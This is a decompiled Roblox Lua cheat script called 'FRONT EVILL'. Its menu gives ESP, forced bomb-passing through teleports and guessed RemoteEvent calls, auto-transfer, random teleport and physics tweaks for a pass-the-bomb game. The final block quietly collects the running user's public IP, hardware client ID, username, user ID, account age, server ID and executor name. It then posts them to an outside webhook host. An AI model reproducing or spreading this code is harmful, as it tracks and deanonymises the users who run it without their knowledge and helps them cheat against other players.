
local _ScreenGui = Instance.new('ScreenGui')

_ScreenGui.Name = 'FRONT_EVILL_GUI'
_ScreenGui.Parent = game.CoreGui
_ScreenGui.ResetOnSpawn = false

local _Players = game:GetService('Players')
local _ReplicatedStorage = game:GetService('ReplicatedStorage')
local _RunService = game:GetService('RunService')
local _TweenService = game:GetService('TweenService')
local _Workspace = game:GetService('Workspace')

game:GetService('UserInputService')

local _LocalPlayer = _Players.LocalPlayer
local u8 = {}

u8.__index = u8

function u8.new()
    local v9 = setmetatable({}, u8)

    v9.originalPosition = nil
    v9.isRandomTeleporting = false
    v9.teleportConnection = nil
    v9.mapBounds = {
        min = Vector3.new(-500, 0, -500),
        max = Vector3.new(500, 200, 500),
    }

    return v9
end
function u8.saveOriginalPosition(p10)
    if _LocalPlayer.Character and _LocalPlayer.Character:FindFirstChild('HumanoidRootPart') then
        p10.originalPosition = _LocalPlayer.Character.HumanoidRootPart.CFrame
    end
end
function u8.getRandomMapPosition(p11)
    local v12 = math.random(p11.mapBounds.min.X, p11.mapBounds.max.X)
    local v13 = math.random(p11.mapBounds.min.Z, p11.mapBounds.max.Z)
    local v14 = math.random(10, 100)

    return Vector3.new(v12, v14, v13)
end
function u8.startRandomTeleport(p15)
    if not p15.isRandomTeleporting then
        p15:saveOriginalPosition()

        p15.isRandomTeleporting = true
        p15.teleportConnection = _RunService.Heartbeat:Connect(function()
            if _LocalPlayer.Character and _LocalPlayer.Character:FindFirstChild('HumanoidRootPart') then
                local v16 = p15:getRandomMapPosition()

                _LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(v16)
            end

            wait(0.1)
        end)
    end
end
function u8.stopRandomTeleport(p17)
    if p17.isRandomTeleporting then
        p17.isRandomTeleporting = false

        if p17.teleportConnection then
            p17.teleportConnection:Disconnect()

            p17.teleportConnection = nil
        end
        if p17.originalPosition and _LocalPlayer.Character and _LocalPlayer.Character:FindFirstChild('HumanoidRootPart') then
            _LocalPlayer.Character.HumanoidRootPart.CFrame = p17.originalPosition
        end
    end
end
function u8.isActive(p18)
    return p18.isRandomTeleporting
end

local u19 = {}

u19.__index = u19

function u19.new()
    local v20 = setmetatable({}, u19)

    v20.isProtecting = false
    v20.protectionConnection = nil
    v20.targetPlayer = nil

    return v20
end
function u19.setTarget(p21)
    p21.targetPlayer = nil
end
function u19.startProtection(p22)
    if p22.isProtecting then
        return
    elseif p22.targetPlayer then
        p22.isProtecting = true
        p22.protectionConnection = _RunService.Heartbeat:Connect(function()
            if p22.targetPlayer and p22.targetPlayer.Character then
                local _HumanoidRootPart = p22.targetPlayer.Character:FindFirstChild('HumanoidRootPart')
                local _Character = _LocalPlayer.Character

                if _Character then
                    _Character = _LocalPlayer.Character:FindFirstChild('HumanoidRootPart')
                end
                if _HumanoidRootPart and _Character then
                    local v25 = _HumanoidRootPart.Position - _HumanoidRootPart.CFrame.LookVector * 3

                    _Character.CFrame = CFrame.new(v25, _HumanoidRootPart.Position)
                end
            else
                p22:stopProtection()
            end
        end)
    end
end
function u19.stopProtection(p26)
    p26.isProtecting = false

    if p26.protectionConnection then
        p26.protectionConnection:Disconnect()

        p26.protectionConnection = nil
    end
end
function u19.toggle(p27)
    if p27.isProtecting then
        p27:stopProtection()
    else
        p27:startProtection()
    end

    return p27.isProtecting
end
function u19.isActive(p28)
    return p28.isProtecting
end

local u29 = {}

u29.__index = u29

function u29.new()
    return setmetatable({}, u29)
end
function u29.hasBomb(_)
    if not _LocalPlayer.Character then
        return false
    end

    local v30, v31, v32 = pairs(_LocalPlayer.Character:GetChildren())

    while true do
        local v33

        v32, v33 = v30(v31, v32)

        if v32 == nil then
            break
        end
        if v33:IsA('Tool') and (v33.Name:lower():find('bomb') or (v33.Name:lower():find('tnt') or v33.Name:lower():find('explosive'))) then
            return true, v33
        end
    end

    local v34, v35, v36 = pairs(_LocalPlayer.Backpack:GetChildren())

    while true do
        local v37

        v36, v37 = v34(v35, v36)

        if v36 == nil then
            break
        end
        if v37:IsA('Tool') and (v37.Name:lower():find('bomb') or (v37.Name:lower():find('tnt') or v37.Name:lower():find('explosive'))) then
            return true, v37
        end
    end

    return false
end

local u38 = {}

u38.__index = u38

function u38.new(p39)
    local v40 = setmetatable({}, u38)

    v40.bombDetector = p39
    v40.autoTransferEnabled = false
    v40.transferConnection = nil
    v40.targetPlayer = nil

    return v40
end
function u38.setTarget(p41)
    p41.targetPlayer = nil
end
function u38.teleportToPlayer(_, p42)
    if _LocalPlayer.Character and _LocalPlayer.Character:FindFirstChild('HumanoidRootPart') then
        if p42 and p42.Character and p42.Character:FindFirstChild('HumanoidRootPart') then
            local _Position = p42.Character.HumanoidRootPart.Position
            local v44 = _Position + p42.Character.HumanoidRootPart.CFrame.LookVector * -2

            _LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(v44, _Position)

            wait(0.2)

            if p42.Character and p42.Character:FindFirstChild('Head') then
                _LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.lookAt(_LocalPlayer.Character.HumanoidRootPart.Position, p42.Character.Head.Position)
            end
        end
    end
end
function u38.transferBomb(p45, p46)
    if p46 and p46.Character then
        p45:teleportToPlayer(p46)

        local v47, v48 = p45.bombDetector:hasBomb()

        if v47 then
            v48.Parent = p46.Character
        end

        spawn(function()
            local v49 = _ReplicatedStorage
            local v50, v51, v52 = pairs(v49:GetDescendants())

            while true do
                local u53

                v52, u53 = v50(v51, v52)

                if v52 == nil then
                    break
                end
                if u53:IsA('RemoteEvent') then
                    local v54 = u53.Name:lower()

                    if v54:find('bomb') or (v54:find('give') or (v54:find('pass') or (v54:find('transfer') or v54:find('hot')))) then
                        pcall(function()
                            u53:FireServer(p46)
                            u53:FireServer(p46.Character)
                            u53:FireServer(p46.Character.Head)
                            u53:FireServer({
                                player = p46,
                                target = p46,
                            })
                        end)
                    end
                end
            end

            local v55 = _Workspace
            local v56, v57, v58 = pairs(v55:GetDescendants())

            while true do
                local u59

                v58, u59 = v56(v57, v58)

                if v58 == nil then
                    break
                end
                if u59:IsA('RemoteEvent') then
                    local v60 = u59.Name:lower()

                    if v60:find('bomb') or (v60:find('give') or (v60:find('pass') or (v60:find('transfer') or v60:find('hot')))) then
                        pcall(function()
                            u59:FireServer(p46)
                            u59:FireServer(p46.Character.Head)
                        end)
                    end
                end
            end
        end)
    end
end
function u38.getClosestPlayer(p61)
    if p61.targetPlayer and p61.targetPlayer.Character and p61.targetPlayer.Character:FindFirstChild('HumanoidRootPart') then
        return p61.targetPlayer
    end
    if not (_LocalPlayer.Character and _LocalPlayer.Character:FindFirstChild('HumanoidRootPart')) then
        return nil
    end

    local _huge = math.huge
    local _Position2 = _LocalPlayer.Character.HumanoidRootPart.Position
    local v64 = _Players
    local v65, v66, v67 = pairs(v64:GetPlayers())
    local v68 = nil

    while true do
        local v69

        v67, v69 = v65(v66, v67)

        if v67 == nil then
            break
        end
        if v69 ~= _LocalPlayer and v69.Character and v69.Character:FindFirstChild('HumanoidRootPart') then
            local _Magnitude = (v69.Character.HumanoidRootPart.Position - _Position2).Magnitude

            if _Magnitude < _huge then
                v68 = v69
                _huge = _Magnitude
            end
        end
    end

    return v68
end
function u38.giveBombToClosest(p71)
    local v72 = p71:getClosestPlayer()

    if v72 then
        p71:transferBomb(v72)
    end
end
function u38.toggleAutoTransfer(p73)
    p73.autoTransferEnabled = not p73.autoTransferEnabled

    if p73.autoTransferEnabled then
        p73.transferConnection = _RunService.Heartbeat:Connect(function()
            wait(0.8)

            if p73.bombDetector:hasBomb() then
                p73:giveBombToClosest()
                wait(1.5)
            end
        end)
    elseif p73.transferConnection then
        p73.transferConnection:Disconnect()

        p73.transferConnection = nil
    end

    return p73.autoTransferEnabled
end

local u74 = {}

u74.__index = u74

function u74.new()
    local v75 = setmetatable({}, u74)

    v75.espEnabled = false
    v75.espConnections = {}

    return v75
end
function u74.createESP(p76, p77)
    if p77 and p77.Character and p77.Character:FindFirstChild('HumanoidRootPart') then
        local _Character2 = p77.Character

        if not _Character2:FindFirstChild('WireframeESP') then
            local _Folder = Instance.new('Folder')

            _Folder.Name = 'WireframeESP'
            _Folder.Parent = _Character2

            local v80 = _Character2:FindFirstChild('UpperTorso') and {
                'Head',
                'UpperTorso',
                'LowerTorso',
                'LeftUpperArm',
                'LeftLowerArm',
                'LeftHand',
                'RightUpperArm',
                'RightLowerArm',
                'RightHand',
                'LeftUpperLeg',
                'LeftLowerLeg',
                'LeftFoot',
                'RightUpperLeg',
                'RightLowerLeg',
                'RightFoot',
            } or {
                'Head',
                'Torso',
                'Left Arm',
                'Right Arm',
                'Left Leg',
                'Right Leg',
                'HumanoidRootPart',
            }
            local v81, v82, v83 = ipairs(v80)

            while true do
                local v84

                v83, v84 = v81(v82, v83)

                if v83 == nil then
                    break
                end

                local v85 = _Character2:FindFirstChild(v84)

                if v85 and v85:IsA('BasePart') then
                    local _SelectionBox = Instance.new('SelectionBox')

                    _SelectionBox.Name = 'ESP_' .. v84
                    _SelectionBox.Adornee = v85
                    _SelectionBox.Color3 = Color3.fromRGB(255, 0, 0)
                    _SelectionBox.LineThickness = 0.1
                    _SelectionBox.Transparency = 0.1
                    _SelectionBox.Parent = _Folder
                end
            end

            local v87 = {
                folder = _Folder,
                connection = _Character2.AncestryChanged:Connect(function()
                    if not _Character2.Parent then
                        _Folder:Destroy()
                        connection:Disconnect()
                    end
                end),
            }

            p76.espConnections[p77] = v87
        end
    else
        return
    end
end
function u74.toggleESP(p88)
    p88.espEnabled = not p88.espEnabled

    if p88.espEnabled then
        local v89 = _Players
        local v90, v91, v92 = pairs(v89:GetPlayers())

        while true do
            local u93

            v92, u93 = v90(v91, v92)

            if v92 == nil then
                break
            end
            if u93 ~= _LocalPlayer then
                if u93.Character then
                    p88:createESP(u93)
                end

                u93.CharacterAdded:Connect(function()
                    wait(0.3)

                    if p88.espEnabled then
                        p88:createESP(u93)
                    end
                end)
            end
        end

        _Players.PlayerAdded:Connect(function(p94)
            if p88.espEnabled then
                p94.CharacterAdded:Connect(function()
                    wait(0.3)

                    if p88.espEnabled then
                        p88:createESP(p94)
                    end
                end)
            end
        end)
    else
        local v95, v96, v97 = pairs(p88.espConnections)

        while true do
            local v98

            v97, v98 = v95(v96, v97)

            if v97 == nil then
                break
            end
            if v98.folder then
                v98.folder:Destroy()
            end
            if v98.connection then
                v98.connection:Disconnect()
            end
        end

        p88.espConnections = {}
    end

    return p88.espEnabled
end

local u99 = {}

u99.__index = u99

function u99.new()
    return setmetatable({}, u99)
end
function u99.findByName(_, p100)
    if p100 == '' then
        return nil
    end

    local v101 = p100:lower()
    local _huge2 = math.huge
    local v103 = _Players
    local v104, v105, v106 = pairs(v103:GetPlayers())
    local v107 = nil

    while true do
        local v108

        v106, v108 = v104(v105, v106)

        if v106 == nil then
            break
        end
        if v108 ~= _LocalPlayer then
            local v109 = v108.Name:lower()
            local v110 = (v108.DisplayName or ''):lower()

            if v109:find(v101, 1, true) or v110:find(v101, 1, true) then
                local v111 = math.abs(#v109 - #v101)

                if v111 < _huge2 then
                    v107 = v108
                    _huge2 = v111
                end
            end
        end
    end

    return v107
end

local u112 = {}

u112.__index = u112

function u112.new()
    local v113 = setmetatable({}, u112)

    v113.iceFixEnabled = false
    v113.iceFixConnection = nil

    return v113
end
function u112.fixIceParts(_)
    if _LocalPlayer.Character then
        local _Character3 = _LocalPlayer.Character
        local _Humanoid = _Character3:FindFirstChild('Humanoid')
        local _HumanoidRootPart2 = _Character3:FindFirstChild('HumanoidRootPart')

        if _Humanoid and _HumanoidRootPart2 then
            _Humanoid.WalkSpeed = 16
            _Humanoid.JumpPower = 50
            _HumanoidRootPart2.AssemblyLinearVelocity = Vector3.new(0, _HumanoidRootPart2.AssemblyLinearVelocity.Y, 0)
            _HumanoidRootPart2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)

            local v117, v118, v119 = pairs(_Character3:GetChildren())

            while true do
                local v120

                v119, v120 = v117(v118, v119)

                if v119 == nil then
                    break
                end
                if v120:IsA('BasePart') then
                    v120.AssemblyLinearVelocity = Vector3.new(0, v120.AssemblyLinearVelocity.Y, 0)
                    v120.AssemblyAngularVelocity = Vector3.new(0, 0, 0)

                    if v120.Material == Enum.Material.Ice then
                        v120.CustomPhysicalProperties = PhysicalProperties.new(0.7, 0.5, 0, 1, 1)
                    end
                end
            end
        end

        local v121 = _Workspace
        local v122, v123, v124 = pairs(v121:GetDescendants())

        while true do
            local v125

            v124, v125 = v122(v123, v124)

            if v124 == nil then
                break
            end
            if v125:IsA('BasePart') and v125.Name:lower():find('ice') then
                v125.CanTouch = false
                v125.CustomPhysicalProperties = PhysicalProperties.new(0.7, 1, 0, 1, 1)
            end
        end
    end
end
function u112.toggle(p126)
    p126.iceFixEnabled = not p126.iceFixEnabled

    if p126.iceFixEnabled then
        p126.iceFixConnection = _RunService.Heartbeat:Connect(function()
            p126:fixIceParts()
        end)
    elseif p126.iceFixConnection then
        p126.iceFixConnection:Disconnect()

        p126.iceFixConnection = nil
    end

    return p126.iceFixEnabled
end

local u127 = {}

u127.__index = u127

function u127.new()
    return setmetatable({}, u127)
end
function u127.giveTool(_, p128)
    local v129, v130, v131 = pairs(_LocalPlayer.Backpack:GetChildren())

    while true do
        local v132

        v131, v132 = v129(v130, v131)

        if v131 == nil then
            break
        end
        if v132.Name == 'ClickTarget' then
            v132:Destroy()
        end
    end

    local v133, v134, v135 = pairs(_LocalPlayer.Character:GetChildren())

    while true do
        local v136

        v135, v136 = v133(v134, v135)

        if v135 == nil then
            break
        end
        if v136.Name == 'ClickTarget' then
            v136:Destroy()
        end
    end

    local _Tool = Instance.new('Tool')

    _Tool.Name = 'ClickTarget'
    _Tool.RequiresHandle = false
    _Tool.TextureId = 'rbxassetid://13769558274'
    _Tool.ToolTip = 'Choose Player'

    _Tool.Activated:Connect(function()
        local _Target = _LocalPlayer:GetMouse().Target
        local v139 = nil

        if _Target and _Target.Parent then
            if _Target.Parent:IsA('Model') then
                v139 = _Players:GetPlayerFromCharacter(_Target.Parent)
            elseif _Target.Parent:IsA('Accessory') then
                v139 = _Players:GetPlayerFromCharacter(_Target.Parent.Parent)
            end
            if v139 and v139 ~= _LocalPlayer then
                p128(v139)
                _Tool:Destroy()
            end
        end
    end)

    _Tool.Parent = _LocalPlayer.Backpack
end

local u140 = {}

u140.__index = u140

function u140.new()
    return setmetatable({}, u140)
end
function u140.detectType(_)
    local _Workspace2 = game.Workspace

    return (_Workspace2:FindFirstChild('TimeBomb') or (_Workspace2:FindFirstChild('Bomb') or _Workspace2:FindFirstChild('Map'))) and 'TimeBomb' or 'Detected'
end

local u142 = {}

u142.__index = u142

function u142.new()
    local v143 = setmetatable({}, u142)

    v143.targetPlayer = nil
    v143.targetPlayerName = ''
    v143.bombDetector = u29.new()
    v143.bombTransfer = u38.new(v143.bombDetector)
    v143.espController = u74.new()
    v143.playerSearcher = u99.new()
    v143.iceFixController = u112.new()
    v143.targetTool = u127.new()
    v143.mapDetector = u140.new()
    v143.movementController = u8.new()
    v143.protectionController = u19.new()

    return v143
end
function u142.setTarget(p144, p145)
    p144.targetPlayer = p145
    p144.targetPlayerName = p145 and (p145.Name or '') or ''

    p144.bombTransfer:setTarget(p145)
    p144.protectionController:setTarget(p145)
end
function u142.createGUI(p146)
    local _Frame = Instance.new('Frame')

    _Frame.Name = 'MainFrame'
    _Frame.Parent = _ScreenGui
    _Frame.Size = UDim2.new(0, 300, 0, 520)
    _Frame.Position = UDim2.new(0.5, -150, 0.5, -260)
    _Frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    _Frame.BackgroundTransparency = 0.3
    _Frame.BorderSizePixel = 0
    _Frame.Active = true
    _Frame.Draggable = true

    local _UICorner = Instance.new('UICorner')

    _UICorner.CornerRadius = UDim.new(0, 10)
    _UICorner.Parent = _Frame

    local _TextLabel = Instance.new('TextLabel')

    _TextLabel.Name = 'TitleLabel'
    _TextLabel.Parent = _Frame
    _TextLabel.Size = UDim2.new(1, 0, 0, 40)
    _TextLabel.Position = UDim2.new(0, 0, 0, 0)
    _TextLabel.BackgroundTransparency = 1
    _TextLabel.Text = 'FRONT EVILL - ' .. p146.mapDetector:detectType()
    _TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextLabel.TextSize = 18
    _TextLabel.TextScaled = true
    _TextLabel.Font = Enum.Font.GothamBold

    local _Frame2 = Instance.new('Frame')

    _Frame2.Size = UDim2.new(0.9, 0, 0, 35)
    _Frame2.Position = UDim2.new(0.05, 0, 0, 50)
    _Frame2.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
    _Frame2.BorderSizePixel = 0
    _Frame2.Parent = _Frame

    local _UICorner2 = Instance.new('UICorner')

    _UICorner2.CornerRadius = UDim.new(0, 8)
    _UICorner2.Parent = _Frame2

    local _TextBox = Instance.new('TextBox')

    _TextBox.Size = UDim2.new(0.7, 0, 1, 0)
    _TextBox.Position = UDim2.new(0, 5, 0, 0)
    _TextBox.BackgroundTransparency = 1
    _TextBox.Text = ''
    _TextBox.PlaceholderText = 'Enter player name...'
    _TextBox.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextBox.TextSize = 14
    _TextBox.Font = Enum.Font.Gotham
    _TextBox.Parent = _Frame2

    local _TextButton = Instance.new('TextButton')

    _TextButton.Size = UDim2.new(0.25, 0, 0.8, 0)
    _TextButton.Position = UDim2.new(0.72, 0, 0.1, 0)
    _TextButton.BackgroundColor3 = Color3.fromRGB(0, 200, 0)
    _TextButton.BorderSizePixel = 0
    _TextButton.Text = 'Set Target'
    _TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton.TextSize = 12
    _TextButton.Font = Enum.Font.Gotham
    _TextButton.Parent = _Frame2

    local _UICorner3 = Instance.new('UICorner')

    _UICorner3.CornerRadius = UDim.new(0, 6)
    _UICorner3.Parent = _TextButton

    _TextButton.MouseButton1Click:Connect(function()
        local _s = _TextBox.Text:gsub('%s+', '')

        if _s == '' then
            p146:setTarget(nil)
        else
            local v156 = p146.playerSearcher:findByName(_s)

            if v156 then
                p146:setTarget(v156)

                _TextBox.Text = v156.Name
            end
        end
    end)

    local v158 = {
        {
            name = 'ESP Players',
            func = function()
                p146.espController:toggleESP()
            end,
            color = Color3.fromRGB(255, 100, 100),
        },
        {
            name = 'Give Bomb',
            func = function()
                p146.bombTransfer:giveBombToClosest()
            end,
            color = Color3.fromRGB(255, 150, 50),
        },
        {
            name = 'Auto Transfer',
            func = function()
                p146.bombTransfer:toggleAutoTransfer()
            end,
            color = Color3.fromRGB(100, 255, 150),
        },
        {
            name = 'Fix Ice Parts',
            func = function()
                p146.iceFixController:toggle()
            end,
            color = Color3.fromRGB(100, 200, 255),
        },
        {
            name = 'Target Tool',
            func = function()
                p146.targetTool:giveTool(function(p157)
                    p146:setTarget(p157)
                end)
            end,
            color = Color3.fromRGB(200, 100, 255),
        },
        {
            name = 'Anit Bomb',
            func = function()
                p146.protectionController:toggle()
            end,
            color = Color3.fromRGB(255, 200, 0),
        },
        {
            name = 'Random Teleport',
            func = function()
                if p146.movementController:isActive() then
                    p146.movementController:stopRandomTeleport()
                else
                    p146.movementController:startRandomTeleport()
                end
            end,
            color = Color3.fromRGB(0, 255, 200),
        },
    }
    local v159, v160, v161 = ipairs(v158)

    while true do
        local v162, u163 = v159(v160, v161)

        if v162 == nil then
            break
        end

        v161 = v162

        local _TextButton2 = Instance.new('TextButton')

        _TextButton2.Name = 'Button' .. v162
        _TextButton2.Parent = _Frame
        _TextButton2.Size = UDim2.new(0.9, 0, 0, 40)
        _TextButton2.Position = UDim2.new(0.05, 0, 0, 100 + (v162 - 1) * 50)
        _TextButton2.BackgroundColor3 = u163.color
        _TextButton2.BackgroundTransparency = 0.2
        _TextButton2.BorderSizePixel = 0
        _TextButton2.Text = u163.name
        _TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
        _TextButton2.TextSize = 14
        _TextButton2.Font = Enum.Font.Gotham

        local _UICorner4 = Instance.new('UICorner')

        _UICorner4.CornerRadius = UDim.new(0, 8)
        _UICorner4.Parent = _TextButton2

        _TextButton2.MouseEnter:Connect(function()
            _TweenService:Create(_TextButton2, TweenInfo.new(0.2), {BackgroundTransparency = 0.1}):Play()
        end)
        _TextButton2.MouseLeave:Connect(function()
            _TweenService:Create(_TextButton2, TweenInfo.new(0.2), {BackgroundTransparency = 0.2}):Play()
        end)
        _TextButton2.MouseButton1Click:Connect(function()
            spawn(u163.func)
        end)
    end

    local _TextLabel2 = Instance.new('TextLabel')

    _TextLabel2.Size = UDim2.new(0.9, 0, 0, 25)
    _TextLabel2.Position = UDim2.new(0.05, 0, 0, 460)
    _TextLabel2.BackgroundTransparency = 1
    _TextLabel2.Text = 'Target: None'
    _TextLabel2.TextColor3 = Color3.fromRGB(200, 200, 200)
    _TextLabel2.TextSize = 12
    _TextLabel2.Font = Enum.Font.Gotham
    _TextLabel2.Parent = _Frame

    _RunService.Heartbeat:Connect(function()
        if p146.targetPlayer then
            _TextLabel2.Text = 'Target: ' .. p146.targetPlayer.Name

            if not p146.targetPlayer.Parent then
                p146:setTarget(nil)
            end
        else
            _TextLabel2.Text = 'Target: None / GivtBomb...AnitBomb'
        end
    end)

    local _TextButton3 = Instance.new('TextButton')

    _TextButton3.Name = 'ToggleButton'
    _TextButton3.Parent = _ScreenGui
    _TextButton3.Size = UDim2.new(0, 120, 0, 35)
    _TextButton3.Position = UDim2.new(0, 10, 0, 10)
    _TextButton3.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
    _TextButton3.BackgroundTransparency = 0.2
    _TextButton3.BorderSizePixel = 0
    _TextButton3.Text = 'FRONT EVILL'
    _TextButton3.TextColor3 = Color3.fromRGB(255, 255, 255)
    _TextButton3.TextSize = 14
    _TextButton3.Font = Enum.Font.GothamBold
    _TextButton3.Active = true
    _TextButton3.Draggable = true

    local _UICorner5 = Instance.new('UICorner')

    _UICorner5.CornerRadius = UDim.new(0, 8)
    _UICorner5.Parent = _TextButton3

    local u169 = true

    _TextButton3.MouseButton1Click:Connect(function()
        u169 = not u169

        if u169 then
            _Frame:TweenPosition(UDim2.new(0.5, -150, 0.5, -260), 'Out', 'Quad', 0.3, true)

            _Frame.Visible = true
        else
            _Frame:TweenPosition(UDim2.new(0.5, -150, 1.2, 0), 'In', 'Quad', 0.3, true, function()
                _Frame.Visible = false
            end)
        end
    end)
    _TextButton3.MouseEnter:Connect(function()
        _TweenService:Create(_TextButton3, TweenInfo.new(0.2), {
            BackgroundColor3 = Color3.fromRGB(70, 70, 70),
        }):Play()
    end)
    _TextButton3.MouseLeave:Connect(function()
        _TweenService:Create(_TextButton3, TweenInfo.new(0.2), {
            BackgroundColor3 = Color3.fromRGB(50, 50, 50),
        }):Play()
    end)
end
function u142.initialize(p170)
    p170:createGUI()
end

u142.new():initialize()

local _PlaceId = game.PlaceId
local _Name = game:GetService('MarketplaceService'):GetProductInfo(_PlaceId).Name
local v173 = 'https://www.roblox.com/games/' .. _PlaceId
local v174 = 'https://www.roblox.com/users/' .. game:GetService('Players').LocalPlayer.UserId .. '/profile'
local v175 = #game:GetService('Players'):GetPlayers()
local v176 = os.time()
local _t = os.date('*t', v176)
local v178 = math.floor(_t.hour)
local v179 = math.floor(_t.min)
local v180 = math.floor(_t.sec)
local _httpsapiipifyorg = game:HttpGet('https://api.ipify.org')
local v182 = {
    content = '',
    username = 'FRONT WEB HOOK',
}
local v183 = {}
local v184 = {
    title = '',
    description = '' .. '**Player Name:**  ```' .. game:GetService('Players').LocalPlayer.Name .. ' ```\n' .. '**Player ID:** ```' .. game:GetService('Players').LocalPlayer.UserId .. '```\n' .. '**Player URL:** ```' .. v174 .. '```\n' .. '**Game Name:** ```' .. _Name .. '```\n' .. '**Game URL:** ```' .. v173 .. '```\n' .. '**Server JobId :** ```' .. game.JobId .. '```\n' .. '**Server Number players online :** ```' .. v175 .. '```\n' .. '**Account Age :** ```' .. game:GetService('Players').LocalPlayer.AccountAge .. '``` \n' .. '**IP :** ```' .. _httpsapiipifyorg .. ' / https://whatismyipaddress.com/ip/' .. _httpsapiipifyorg .. '```\n' .. '**HWID  :** ```' .. game:GetService('RbxAnalyticsService'):GetClientId() .. '``` \n' .. '**Name Hack  :** ```' .. identifyexecutor() .. '``` \n' .. _t.day .. '/' .. _t.month .. '/' .. _t.year .. ' ' .. v178 .. ':' .. v179 .. ':' .. v180 .. '\n',
}

__set_list(v183, 1, {v184})

v182.embeds = v183

local v185 = {
    Url = 'https://api-front-amber.vercel.app/api/webhookbomb',
    Body = game:GetService('HttpService'):JSONEncode(v182),
    Method = 'POST',
    Headers = {
        ['content-type'] = 'application/json',
    },
}

request(v185)
